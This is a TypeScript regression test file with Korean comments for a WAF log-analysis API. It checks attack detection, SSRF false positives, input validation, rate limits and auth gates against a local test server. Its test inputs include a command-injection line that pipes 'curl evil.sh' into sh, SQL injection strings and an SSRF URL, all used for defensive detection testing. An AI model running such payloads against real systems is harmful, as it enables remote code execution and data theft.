/**
 * P1(F01~F05) 긴급 수정 회귀 테스트.
 *
 * 실행: `npm test` (node --import tsx --test tests/*.test.ts)
 *
 * 원칙:
 * - 모든 요청은 로컬 임시 포트(127.0.0.1)의 프로세스 내 Express 앱으로만 보낸다.
 *   절대 운영 서버에 대한 테스트가 아니다.
 * - GEMINI_API_KEY를 강제로 제거하여 "LLM 비활성" 경로(시그니처/로컬 휴리스틱 폴백)만 검증한다.
 * - 각 테스트는 독립적인 앱 인스턴스를 사용한다(레이트리밋 등 상태 격리).
 */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import type { AddressInfo } from 'node:net';
import type { Express } from 'express';
import { createApiApp } from '../server/app.ts';
import { computeKillChains } from '../src/data/knowledgeBase.ts';
import { computeOrgRiskScore } from '../src/lib/riskScore.ts';
import type {
  AnalyzedEvent,
  EnrichedSecurityEvent,
  LabelStatus,
} from '../src/types/security.ts';
// [F07] 인증 게이트 도입에 따라 보호된 API 테스트는 데모 세션 쿠키를 동반해야 한다.
import { signInDev, authHeaders } from './testAuth.ts';

// LLM 비활성 보장: 호스트 셸/CI에 키가 있더라도 분석 경로는 항상 로컬 폴백이다.
delete process.env.GEMINI_API_KEY;

interface AnalyzeEventJson {
  attackId: string;
  tacticId: string;
  capecId: string;
  cweId: string;
  confidence: number;
  baseSeverityScore: number;
  suppressedAsNoise: boolean;
  [key: string]: unknown;
}

interface AnalyzeResponseJson {
  events: AnalyzeEventJson[];
  usedFallback?: boolean;
  excludedLineCount?: number;
  lineLimitNotice?: string;
}

async function startApp(app: Express): Promise<{ origin: string; close: () => Promise<void> }> {
  const server = app.listen(0, '127.0.0.1');
  await new Promise<void>((resolve) => server.once('listening', resolve));
  const address = server.address();
  if (!address || typeof address === 'string') {
    throw new Error('임시 포트를 할당하지 못했습니다.');
  }
  const { port } = address as AddressInfo;
  return {
    origin: `http://127.0.0.1:${port}`,
    close: () =>
      new Promise<void>((resolve, reject) => {
        server.close((err) => (err ? reject(err) : resolve()));
      }),
  };
}

async function postAnalyze(origin: string, body: unknown): Promise<{ status: number; data: AnalyzeResponseJson }> {
  // [F07] /api/analyze-logs는 인증 필수 — 테넌트 'test'의 admin 세션으로 호출한다.
  const cookie = await signInDev(origin, 'admin@test.local');
  const resp = await fetch(`${origin}/api/analyze-logs`, {
    method: 'POST',
    headers: authHeaders(cookie, { 'content-type': 'application/json' }),
    body: JSON.stringify(body),
  });
  const data = (await resp.json()) as AnalyzeResponseJson;
  return { status: resp.status, data };
}

async function analyzeSingleLine(origin: string, line: string): Promise<AnalyzeEventJson> {
  const { status, data } = await postAnalyze(origin, {
    rawLogs: line,
    sourceType: 'WAF',
    fileFormat: 'auto',
  });
  assert.equal(status, 200, `단일 라인 분석이 200이 아님: ${status}`);
  assert.equal(data.events.length, 1);
  return data.events[0];
}

// ---------------------------------------------------------------------------
// F03 — 공격 로그의 정상(200 OK·/health) 억제 우회 수정
// ---------------------------------------------------------------------------

test('F03: "200 OK" 접미 SQL 인젝션은 정상으로 억제되지 않고 탐지된다', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const evt = await analyzeSingleLine(origin, 'GET /?q=union select password from users 200 OK');
    assert.equal(evt.attackId, 'T1190');
    assert.notEqual(evt.attackId, 'BENIGN');
    assert.equal(evt.suppressedAsNoise, false, '공격 페이로드가 오탐 억제로 처리되면 안 된다');
  } finally {
    await close();
  }
});

test('F03: /health 쿼리스트링에 명령 인젝션이 있으면 정상 판정하지 않는다', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const evt = await analyzeSingleLine(origin, 'GET /health?x=;curl evil.sh|sh');
    assert.notEqual(evt.attackId, 'BENIGN', '헬스체크 경로라는 이유만으로 억제하면 안 된다');
    assert.equal(evt.suppressedAsNoise, false);
    assert.ok(evt.attackId.length > 0 && evt.attackId !== 'UNKNOWN', '공격 기법으로 분류되어야 한다');
  } finally {
    await close();
  }
});

test('F03: 순수 헬스체크(GET /health)는 계속 정상(BENIGN) 억제된다', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const evt = await analyzeSingleLine(origin, 'GET /health');
    assert.equal(evt.suppressedAsNoise, true);
    assert.equal(evt.attackId, '', 'BENIGN 이벤트의 공격 ID는 빈 문자열이다');
  } finally {
    await close();
  }
});

// ---------------------------------------------------------------------------
// F04 — 임의 분류 기본값 제거(UNKNOWN) 및 오탐 SSRF 규칙 수정
// ---------------------------------------------------------------------------

test('F04: 내부 IP가 포함된 DB 오류 로그는 SSRF로 분류하지 않는다', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const evt = await analyzeSingleLine(origin, 'ERROR db connect 127.0.0.1:5432 timeout');
    assert.notEqual(evt.capecId, 'CAPEC-664', 'localhost/127.0.0.1 문자열만으로는 SSRF로 분류하면 안 된다');
    assert.notEqual(evt.cweId, 'CWE-918');
    assert.equal(evt.attackId, 'UNKNOWN', '공격 근거가 없으면 UNKNOWN');
  } finally {
    await close();
  }
});

test('F04: 근거 없는 로그는 UNKNOWN이며 점수·킬체인에서 제외되고 검토 목록에 남는다', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const evt = await analyzeSingleLine(origin, 'user logged in successfully');
    assert.equal(evt.attackId, 'UNKNOWN');
    assert.equal(evt.tacticId, 'UNKNOWN');
    assert.equal(evt.capecId, 'UNKNOWN');
    assert.equal(evt.cweId, 'UNKNOWN');
    assert.equal(evt.confidence, 0, 'UNKNOWN은 신뢰도 0(근거 없음)');
    assert.equal(evt.baseSeverityScore, 0, 'UNKNOWN은 심각도 0(위험도 기여 없음)');
    assert.equal(evt.suppressedAsNoise, false, 'UNKNOWN은 억제하지 않고 검토 목록에 노출해야 한다');
  } finally {
    await close();
  }
});

test('F04: URL 파라미터 경유 내부 호스트 접근은 SSRF로 탐지된다(제어군)', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const evt = await analyzeSingleLine(origin, 'GET /fetch?url=http://127.0.0.1/admin');
    assert.equal(evt.capecId, 'CAPEC-664');
    assert.equal(evt.cweId, 'CWE-918');
  } finally {
    await close();
  }
});

// ---------------------------------------------------------------------------
// F05 — 입력 스키마 검증, 오류 메시지 정리, 한도 초과 줄 수 안내
// ---------------------------------------------------------------------------

test('F05: rawLogs 없는 connectorEntries는 500이 아니라 400을 반환한다', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const { status } = await postAnalyze(origin, {
      connectorEntries: [
        {
          connectorId: 'connector-1',
          sourceType: 'WAF',
          deviceCategory: '단일 보안장비',
          fileFormat: 'clf',
        },
      ],
    });
    assert.equal(status, 400);
  } finally {
    await close();
  }
});

test('F05: rawLogs가 빈 문자열인 connectorEntries도 400을 반환한다', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const { status } = await postAnalyze(origin, {
      connectorEntries: [
        {
          connectorId: 'connector-1',
          sourceType: 'WAF',
          deviceCategory: '단일 보안장비',
          fileFormat: 'clf',
          rawLogs: '   ',
        },
      ],
    });
    assert.equal(status, 400);
  } finally {
    await close();
  }
});

test('F05: 유효한 connectorEntries는 정상 분석된다(제어군)', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const { status, data } = await postAnalyze(origin, {
      connectorEntries: [
        {
          connectorId: 'connector-1',
          sourceType: 'WAF',
          deviceCategory: '단일 보안장비',
          fileFormat: 'clf',
          rawLogs: 'GET /?q=union select 1 from users 200 OK',
        },
      ],
    });
    assert.equal(status, 200);
    assert.equal(data.events.length, 1);
  } finally {
    await close();
  }
});

test('F05: 40줄 입력은 25줄만 분석하고 "15줄 제외" 안내를 반환한다', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const lines = Array.from(
      { length: 40 },
      (_, i) => `2026-12-28T10:00:${String(i % 60).padStart(2, '0')}Z routine access entry ${i}`
    );
    const { status, data } = await postAnalyze(origin, {
      rawLogs: lines.join('\n'),
      sourceType: 'WAF',
      fileFormat: 'auto',
    });
    assert.equal(status, 200);
    assert.equal(data.events.length, 25, '한도는 25줄');
    assert.equal(data.excludedLineCount, 15, '제외된 줄 수를 안내해야 한다');
    assert.match(String(data.lineLimitNotice ?? ''), /15/, '안내 문구에 제외 줄 수(15)가 있어야 한다');
  } finally {
    await close();
  }
});

test('F05: 잘못된 JSON 본문은 500이 아니라 400을 반환한다', async () => {
  const { origin, close } = await startApp(createApiApp());
  try {
    const resp = await fetch(`${origin}/api/analyze-logs`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: '{"rawLogs": ',
    });
    assert.equal(resp.status, 400);
  } finally {
    await close();
  }
});

// ---------------------------------------------------------------------------
// F02 — 알림 API 차단(프로덕션 404) 및 전역 API 레이트리밋
// ---------------------------------------------------------------------------

test('F02: 프로덕션 모드에서도 /api/notify/telegram은 미인증 시 401이다', async () => {
  const previousEnv = process.env.NODE_ENV;
  process.env.NODE_ENV = 'production';
  const { origin, close } = await startApp(createApiApp());
  try {
    const resp = await fetch(`${origin}/api/notify/telegram`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-tenant-id': 'default' },
      body: JSON.stringify({ text: '테스트 알림' }),
    });
    // [F07] 기존 "프로덕션 404" allowlist 게이트는 관리자 인증 게이트로 대체되었다.
    // 미인증 접근은 401, admin이 아니면 403이 반환된다(x-tenant-id 헤더는 신뢰하지 않는다).
    assert.equal(resp.status, 401, '미인증 사용자는 프로덕션 알림 API에 접근할 수 없어야 한다');
  } finally {
    await close();
    if (previousEnv === undefined) delete process.env.NODE_ENV;
    else process.env.NODE_ENV = previousEnv;
  }
});

test('F02: 한도를 초과한 API 호출은 429를 반환한다', async () => {
  process.env.API_RATE_LIMIT_MAX = '3';
  const { origin, close } = await startApp(createApiApp());
  try {
    const statuses: number[] = [];
    for (let i = 0; i < 6; i += 1) {
      const resp = await fetch(`${origin}/api/health`);
      statuses.push(resp.status);
    }
    assert.ok(statuses.includes(429), `429가 발생해야 하나 실제: ${statuses.join(', ')}`);
  } finally {
    delete process.env.API_RATE_LIMIT_MAX;
    await close();
  }
});

// ---------------------------------------------------------------------------
// F04(프론트엔드 엔진) — UNKNOWN의 위험도/킬체인 제외
// ---------------------------------------------------------------------------

const FIXED_NOW = new Date('2026-12-28T12:00:00.000Z');

const UNKNOWN_ENRICHED: EnrichedSecurityEvent = {
  id: 'EVT-UNKNOWN-1',
  timestamp: FIXED_NOW.toISOString(),
  sourceType: 'WAF',
  srcIp: '203.0.113.9',
  dstAsset: {
    assetId: 'asset-1',
    name: '테스트 자산',
    tier: 'Production Edge',
    criticalityWeight: 1,
    ports: [443],
    techStack: [],
    ownerTeam: 'Platform',
  },
  dstPort: 443,
  attackType: '미분류 (UNKNOWN)',
  attackId: 'UNKNOWN',
  tacticId: 'UNKNOWN',
  capecId: 'UNKNOWN',
  cweId: 'UNKNOWN',
  labelStatus: 'UNKNOWN' as LabelStatus,
  confidence: 0,
  baseSeverity: 0,
  assetWeight: 1,
  riskScore: 0,
  rawLogMasked: 'user logged in successfully',
  reasoningKo: '시그니처 미매칭: 근거 없음',
};

test('F04: UNKNOWN 이벤트는 조직 위험도 점수에 기여하지 않는다', () => {
  const result = computeOrgRiskScore([UNKNOWN_ENRICHED], { now: FIXED_NOW, windowHours: null });
  assert.equal(result.score, 0);
  assert.equal(result.eventCount, 0, 'UNKNOWN은 집계 이벤트 수에서 제외된다');
});

test('F04: 실제 공격 이벤트는 점수에 기여한다(과도한 제외 방지 제어군)', () => {
  const attackEvent: EnrichedSecurityEvent = {
    ...UNKNOWN_ENRICHED,
    id: 'EVT-ATTACK-1',
    attackType: 'SQL Injection',
    attackId: 'T1190',
    tacticId: 'TA0001',
    capecId: 'CAPEC-66',
    cweId: 'CWE-89',
    labelStatus: 'AI_PRELABELED',
    confidence: 90,
    baseSeverity: 8,
    riskScore: 8,
    rawLogMasked: 'GET /?q=union select password from users 200 OK',
  };
  const result = computeOrgRiskScore([attackEvent], { now: FIXED_NOW, windowHours: null });
  assert.ok(result.score > 0, '실제 공격 이벤트의 점수는 0보다 커야 한다');
  assert.equal(result.eventCount, 1);
});

function makeAnalyzedEvent(id: string, attackId: string, tacticId: string): AnalyzedEvent {
  return {
    id,
    timestamp: FIXED_NOW.toISOString(),
    sourceType: 'WAF',
    deviceCategory: '단일 보안장비',
    assetId: 'asset-1',
    sourceIp: '203.0.113.9',
    rawLog: 'probe line',
    attackId,
    tacticId,
    capecId: 'CAPEC-1',
    cweId: 'CWE-1',
    matchedBy: 'Local Heuristic',
    confidence: 50,
    baseSeverityScore: 5,
    assetRiskScore: 5,
    suppressedAsNoise: false,
    reasoningKo: '',
  };
}

test('F04: UNKNOWN 이벤트는 킬체인 형성에 참여하지 않는다', () => {
  // UNKNOWN + 실제 전술 1개 → 전술 1개뿐이므로 킬체인 불가
  const chains = computeKillChains([
    makeAnalyzedEvent('EVT-1', 'UNKNOWN', 'UNKNOWN'),
    makeAnalyzedEvent('EVT-2', 'T1190', 'TA0001'),
  ]);
  assert.equal(chains.length, 0, 'UNKNOWN은 전술 집계에 포함되면 안 된다');

  // 실제 전술 2개 → 킬체인 형성(제어군)
  const chains2 = computeKillChains([
    makeAnalyzedEvent('EVT-3', 'T1190', 'TA0001'),
    makeAnalyzedEvent('EVT-4', 'T1059', 'TA0002'),
  ]);
  assert.ok(chains2.length >= 1);
});